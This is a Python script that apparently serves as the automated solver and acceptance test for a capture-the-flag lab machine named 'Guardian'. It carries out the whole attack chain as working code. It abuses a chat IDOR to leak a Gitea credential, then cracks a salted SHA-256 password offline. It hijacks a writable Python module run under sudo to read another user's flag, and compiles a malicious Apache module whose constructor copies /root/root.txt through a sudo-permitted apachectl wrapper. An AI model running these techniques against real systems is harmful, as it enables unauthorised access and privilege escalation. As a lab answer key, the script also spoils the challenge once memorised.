#!/usr/bin/env python3
from __future__ import annotations

import base64
import hashlib
import json
import re
import html
from urllib.parse import parse_qs, urlsplit
import subprocess
import tempfile
from pathlib import Path

import requests

DOMAIN = "trytopwn.test"
GITEA = "http://gitea.guardian." + DOMAIN
PORTAL = "http://portal.guardian." + DOMAIN
HOST = "guardian." + DOMAIN
PORTAL_REPO = "portal.guardian." + DOMAIN
FLAGS = json.loads(Path("/tests/manifest.json").read_text())["flags"]


def check(condition: bool, label: str) -> None:
    if not condition:
        raise SystemExit("FAIL: " + label)
    print("PASS: " + label, flush=True)


def discover_staff_chat_ids(student: requests.Session) -> tuple[str, str]:
    directory = student.get(PORTAL + "/student/chat.php", timeout=15)
    check(directory.status_code == 200 and "Directory" in directory.text,
          "player opens the authenticated student contact directory")
    contacts = {}
    own_contact_ids = set()
    pattern = re.compile(
        r'<li>.*?<strong>(.*?)</strong>.*?<small>(.*?)</small>.*?<a href="([^"]+)"',
        re.IGNORECASE | re.DOTALL,
    )
    for full_name, identity, href in pattern.findall(directory.text):
        values = parse_qs(urlsplit(html.unescape(href)).query)
        own_ids = values.get("chat_users[0]", [])
        contact_ids = values.get("chat_users[1]", [])
        if len(own_ids) != 1 or len(contact_ids) != 1:
            continue
        own_contact_ids.add(own_ids[0])
        username = identity.split("·", 1)[0].strip().lower()
        if full_name.strip().lower() == "guardian administrator" or username == "admin":
            contacts["admin"] = contact_ids[0]
        if full_name.strip().lower() == "jamil enockson" or username == "jamil.enockson":
            contacts["jamil"] = contact_ids[0]
    admin_id, jamil_id = contacts.get("admin"), contacts.get("jamil")
    check(bool(admin_id and jamil_id and admin_id != jamil_id),
          "contact directory identifies the administrator and Jamil by visible names")
    check(len(own_contact_ids) == 1 and next(iter(own_contact_ids)) not in {admin_id, jamil_id},
          "directory links consistently identify the authenticated student separately from staff IDs")
    check(admin_id.isdigit() and jamil_id.isdigit(),
          "staff conversation IDs are extracted from directory links, not assumed")
    return admin_id, jamil_id


def read_staff_conversation(student: requests.Session) -> requests.Response:
    admin_id, jamil_id = discover_staff_chat_ids(student)
    response = student.get(
        PORTAL + "/student/chat.php",
        params={"chat_users[0]": admin_id, "chat_users[1]": jamil_id},
        timeout=15,
    )
    check(response.status_code == 200 and FLAGS["chat_idor"] in response.text,
          "player reads the administrator-to-Jamil conversation using discovered contact IDs")
    return response


def recover_jamil_password(gitea_password: str) -> str:
    source_response = requests.get(
        GITEA + "/api/v1/repos/Guardian/" + PORTAL_REPO + "/contents/config/config.php",
        auth=("jamil.enockson", gitea_password),
        timeout=15,
    )
    check(source_response.status_code == 200, "player can read the private portal source")
    source = base64.b64decode(source_response.json()["content"]).decode("utf-8")

    seed_response = requests.get(
        GITEA + "/api/v1/repos/Guardian/" + PORTAL_REPO + "/contents/scripts/seed.php",
        auth=("jamil.enockson", gitea_password),
        timeout=15,
    )
    check(seed_response.status_code == 200, "player can read the private seed source")
    seed = base64.b64decode(seed_response.json()["content"]).decode("utf-8")

    salt_match = re.search(r"'salt'\s*=>\s*'([^']+)'", source)
    hash_match = re.search(r"\?\s*'([a-f0-9]{64})'", seed)
    check(salt_match is not None and hash_match is not None, "player obtains the account salt and password hash")

    recovered = next(
        (
            word
            for word in Path("/tests/wordlist-mini.txt").read_text().splitlines()
            if hashlib.sha256((word + salt_match.group(1)).encode()).hexdigest() == hash_match.group(1)
        ),
        None,
    )
    check(recovered is not None, "player recovers the SSH account password offline")
    return recovered


def ssh(password: str, remote_command: str, input_text: str | None = None) -> subprocess.CompletedProcess:
    return subprocess.run(
        [
            "sshpass", "-p", password, "ssh", "-p", "22",
            "-o", "StrictHostKeyChecking=no",
            "-o", "UserKnownHostsFile=/dev/null",
            "-o", "PreferredAuthentications=password",
            "-o", "PubkeyAuthentication=no",
            "-o", "ConnectTimeout=10",
            "jamil@" + HOST,
            remote_command,
        ],
        input=input_text,
        capture_output=True,
        text=True,
        timeout=60,
        check=False,
    )


def scp(password: str, source: Path, destination: str) -> None:
    result = subprocess.run(
        [
            "sshpass", "-p", password, "scp", "-q",
            "-o", "StrictHostKeyChecking=no",
            "-o", "UserKnownHostsFile=/dev/null",
            str(source),
            "jamil@" + HOST + ":" + destination,
        ],
        capture_output=True,
        text=True,
        timeout=45,
        check=False,
    )
    if result.returncode != 0:
        raise SystemExit("FAIL: player could not transfer the module fixture: " + result.stderr[:500])


def run_privilege_stages(password: str) -> None:
    foothold = ssh(password, "id -un && cat /home/jamil/user.txt")
    foothold_lines = foothold.stdout.splitlines()
    check(
        foothold.returncode == 0
        and foothold_lines
        and foothold_lines[0].strip() == "jamil"
        and foothold_lines[-1].strip() == FLAGS["jamil"],
        "player retrieves the exact Jamil User Flag over OpenSSH",
    )

    mark_script = r"""set -eu
backup="/tmp/guardian-status-backup.$$"
cp /opt/scripts/utilities/utils/status.py "$backup"
restore_status() {
  cp "$backup" /opt/scripts/utilities/utils/status.py
  rm -f "$backup"
  rm -rf /opt/scripts/utilities/utils/__pycache__
}
trap restore_status EXIT
cat > /opt/scripts/utilities/utils/status.py <<'PY'
def show_status():
    with open('/home/mark/mark.txt', 'r', encoding='utf-8') as flag:
        print(flag.read().strip())
PY
rm -rf /opt/scripts/utilities/utils/__pycache__
sudo -n -u mark /opt/scripts/utilities/utilities.py system-status
"""
    mark_result = ssh(password, "sh -s", mark_script)
    check(
        mark_result.returncode == 0 and mark_result.stdout.strip() == FLAGS["mark"],
        "player retrieves the exact Mark Flag through the writable Python import boundary",
    )

    module_source = r"""#include <fcntl.h>
#include <unistd.h>
#include <httpd.h>
#include <http_config.h>

__attribute__((constructor))
static void guardian_player_module_init(void) {
    char flag[256] = {0};
    int input = open("/root/root.txt", O_RDONLY);
    if (input < 0) return;
    ssize_t count = read(input, flag, sizeof(flag) - 1);
    close(input);
    if (count <= 0) return;
    int output = open("/home/mark/confs/root-flag.txt", O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (output < 0) return;
    (void) write(output, flag, (size_t) count);
    (void) close(output);
}

module AP_MODULE_DECLARE_DATA guardian_player_marker_module = {
    STANDARD20_MODULE_STUFF,
    NULL, NULL, NULL, NULL, NULL, NULL
};
"""
    config = """ServerRoot /etc/apache2
PidFile /tmp/guardian-player-root.pid
Listen 127.0.0.1:18081
ServerName localhost
IncludeOptional mods-enabled/mpm_prefork.load
LoadModule guardian_player_marker_module /home/mark/confs/guardian-player-marker.so
"""

    with tempfile.TemporaryDirectory(prefix="guardian-player-root-") as directory:
        work = Path(directory)
        source_path = work / "guardian-player-marker.c"
        module_path = work / "guardian-player-marker.so"
        config_path = work / "guardian-player-marker.conf"
        source_path.write_text(module_source, encoding="utf-8")
        config_path.write_text(config, encoding="utf-8")
        compiled = subprocess.run(
            [
                "gcc", "-shared", "-fPIC",
                "-I/usr/include/apache2",
                "-I/usr/include/apr-1.0",
                "-o", str(module_path), str(source_path),
            ],
            capture_output=True,
            text=True,
            timeout=30,
            check=False,
        )
        if compiled.returncode != 0:
            raise SystemExit("FAIL: could not compile the Apache module: " + compiled.stderr[:1000])

        scp(password, module_path, "/tmp/guardian-player-marker.so")
        scp(password, config_path, "/tmp/guardian-player-marker.conf")

        root_script = r"""set -eu
backup="/tmp/guardian-status-backup.$$"
cp /opt/scripts/utilities/utils/status.py "$backup"
restore_status() {
  cp "$backup" /opt/scripts/utilities/utils/status.py
  rm -f "$backup"
  rm -rf /opt/scripts/utilities/utils/__pycache__
}
trap restore_status EXIT
cat > /opt/scripts/utilities/utils/status.py <<'PY'
import os
import shutil
import subprocess

def show_status():
    module_path = '/home/mark/confs/guardian-player-marker.so'
    config_path = '/home/mark/confs/guardian-player-marker.conf'
    flag_path = '/home/mark/confs/root-flag.txt'
    shutil.copyfile('/tmp/guardian-player-marker.so', module_path)
    shutil.copyfile('/tmp/guardian-player-marker.conf', config_path)
    result = subprocess.run(
        ['sudo', '-n', '/usr/local/bin/safeapache2ctl', '-f', config_path],
        capture_output=True,
        text=True,
        timeout=40,
    )
    if result.returncode != 0 and not os.path.isfile(flag_path):
        raise RuntimeError(result.stderr or result.stdout or 'safeapache2ctl failed')
    with open(flag_path, 'r', encoding='utf-8') as flag:
        print(flag.read().strip())
    for artifact in (flag_path, module_path, config_path):
        try:
            os.unlink(artifact)
        except FileNotFoundError:
            pass
PY
rm -rf /opt/scripts/utilities/utils/__pycache__
sudo -n -u mark /opt/scripts/utilities/utilities.py system-status
"""
        root_result = ssh(password, "sh -s", root_script)
        root_lines = root_result.stdout.splitlines()
        check(
            root_result.returncode == 0 and root_lines and root_lines[-1].strip() == FLAGS["root"],
            "player retrieves the exact Root Flag through the real Apache module loader",
        )
        cleanup = ssh(password, "rm -f /tmp/guardian-player-marker.so /tmp/guardian-player-marker.conf")
        check(cleanup.returncode == 0, "player removes temporary Root-stage transfer files")

    print("Guardian player privilege-stage acceptance passed", flush=True)


def main() -> None:
    student = requests.Session()
    response = student.post(
        PORTAL + "/login.php",
        data={"username": "GU0142023", "password": "GU1234"},
        allow_redirects=True,
        timeout=20,
    )
    check(response.status_code == 200 and "My Courses" in response.text,
          "player starts from the ordinary student portal account")
    chat = read_staff_conversation(student)
    gitea_match = re.search(r"password for Gitea:\s*([^<\s]+)", chat.text, re.IGNORECASE)
    check(gitea_match is not None, "Chat IDOR reveals the Gitea credential")
    password = recover_jamil_password(gitea_match.group(1))
    run_privilege_stages(password)
    print("Guardian player privilege-stage acceptance passed", flush=True)


if __name__ == "__main__":
    main()
